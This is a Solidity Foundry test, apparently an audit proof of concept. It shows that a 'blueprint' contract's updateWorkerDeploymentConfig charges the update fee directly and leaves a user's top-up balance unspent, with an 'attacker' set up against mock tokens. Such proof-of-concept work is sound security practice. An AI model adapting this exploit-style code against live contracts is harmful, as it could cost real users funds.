// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_511_L05_r1 is ExhibitHarness {
    address attacker;
    bytes32 projId;
    bytes32 reqId;

    function _setup() private {
        attacker = address(0xBEEF);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private {
        projId = keccak256("proj");
        vm.prank(attacker);
        reqId = blueprint.createAgentWithToken(
            projId,
            "base64Proposal",
            address(0x1234),
            "serverURL",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(attacker);
        _protocol(address(blueprint));
        _setup();
        _createAgent();

        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 100e18);
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), 100e18, "topup not credited");

        uint256 balBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(
            address(mockToken), projId, reqId, "updatedConfig"
        );

        // BUG: top-up balance is never read/consumed by the update path
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), 100e18, "topup was consumed");
        // attacker paid the update cost directly despite having a top-up balance
        assertEq(balBefore - mockToken.balanceOf(attacker), 50e18, "update did not charge directly");
    }
}
